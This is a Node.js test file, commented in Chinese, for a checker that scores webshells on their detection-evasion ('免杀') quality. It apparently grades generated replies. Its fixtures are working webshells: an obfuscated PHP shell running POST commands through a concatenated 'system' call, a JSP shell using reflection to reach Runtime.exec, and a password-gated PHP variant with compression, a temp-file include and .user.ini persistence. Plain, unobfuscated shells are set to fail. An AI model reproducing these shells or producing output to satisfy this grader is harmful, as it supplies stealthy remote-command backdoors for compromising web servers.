#!/usr/bin/env node
/**
 * webshell 自检器自测
 *
 *   node test/shellcheck.test.mjs
 *
 * 覆盖：裸马应失败（明文汇聚点）、免杀 PHP 应通过、免杀 JSP 应通过、
 * 无围栏/占位/括号不配对/构造不足 四类失败。
 *
 * @author wzzbl
 */
import assert from 'node:assert/strict';
import { checkWebshell, detectLang, extractCode } from '../lib/shellcheck.js';

const phpGood = [
  '```php',
  '<?php',
  'header("Content-Type: text/plain");',
  '$raw = $_POST["d"] ?? "";',
  '$cmd = base64_decode($raw);',
  '$fn = "sys" . "tem";',
  'if ($cmd !== "") { $fn($cmd); } else { echo "ready"; }',
  '```',
].join('\n');

const phpNaive = [
  '```php',
  '<?php',
  '// shortcut',
  '$x = $_GET["c"];',
  'system($_GET["c"]);',
  '```',
].join('\n');

const jspGood = [
  '```jsp',
  '<%@ page import="java.lang.reflect.*, java.util.Base64" %>',
  '<%',
  'String c = new String(Base64.getDecoder().decode(request.getParameter("d")));',
  'Class<?> k = Class.forName("java.lang.Runtime");',
  'Object rt = k.getMethod("getRuntime").invoke(null);',
  'k.getMethod("exec", String.class).invoke(rt, c);',
  '%>',
  '```',
].join('\n');

const good = checkWebshell(phpGood);
assert.equal(good.ok, true, `免杀 PHP 应通过：${good.reasons.join('；')}`);
assert.equal(good.lang, 'php');
assert.ok(good.techniques.includes('var-call') && good.techniques.includes('encode'), '应识别动态调用与编码');

const naive = checkWebshell(phpNaive);
assert.equal(naive.ok, false, '裸马应失败');
assert.ok(naive.reasons.some((r) => r.includes('明文汇聚点')), '裸马应命中明文汇聚点');

const jsp = checkWebshell(jspGood);
assert.equal(jsp.ok, true, `免杀 JSP 应通过：${jsp.reasons.join('；')}`);
assert.equal(jsp.lang, 'jsp');

const noFence = checkWebshell(phpGood.replace(/```(php)?/g, ''));
assert.equal(noFence.ok, false, '没有围栏应失败');

const withPlaceholder = checkWebshell(phpGood.replace('$cmd = base64_decode($raw);', '$cmd = TODO;'));
assert.equal(withPlaceholder.ok, false, '占位应失败');

const unbalanced = checkWebshell(phpGood.replace('} else { echo "ready"; }', '} else { echo "ready";'));
assert.equal(unbalanced.ok, false, '括号不配对应失败');

const weak = checkWebshell([
  '```php',
  '<?php',
  '$f = $_POST["c"];',
  'echo $f;',
  '```',
].join('\n'));
assert.equal(weak.ok, false, '只有输入没有构造应失败');
assert.ok(weak.reasons.some((r) => r.includes('免杀构造')), '应提示构造不足');

assert.equal(detectLang('<?php echo 1;'), 'php');
assert.equal(detectLang('<% out.print(1); %>'), 'jsp');
assert.equal(detectLang('<%@ Page Language="C#" %><% Response.Write(1); %>'), 'aspx');
assert.equal(extractCode(phpGood).fenced, true);

// 复杂样本：构造多、四层齐（落地层从回复文本里识别）
const complex = checkWebshell([
  '落地用 .user.ini 的 auto_prepend_file。',
  '```php',
  '<?php',
  '$k = $_POST["k"] ?? "";',
  'if (!hash_equals("LAB", $k)) { http_response_code(404); exit; }',
  '$raw = base64_decode($_POST["d"] ?? "");',
  '$cmd = @gzinflate($raw);',
  '$fn = "sys" . "tem";',
  'if (function_exists($fn)) { call_user_func($fn, $cmd); }',
  '$tmp = tempnam(sys_get_temp_dir(), "x"); include $tmp;',
  '```',
].join('\n'));
assert.equal(complex.ok, true, `复杂样本应通过：${complex.reasons.join('；')}`);
assert.ok(complex.score >= 6, `构造数应 ≥6，实际 ${complex.score}`);
assert.equal(complex.coverage, 4, '四层应齐（语法/构造/传输/落地）');

console.log('shellcheck: 9/9 通过（免杀PHP/JSP通过 · 裸马/无围栏/占位/括号/构造不足失败 · 语言识别 · 复杂样本 8 构造 4 层）');
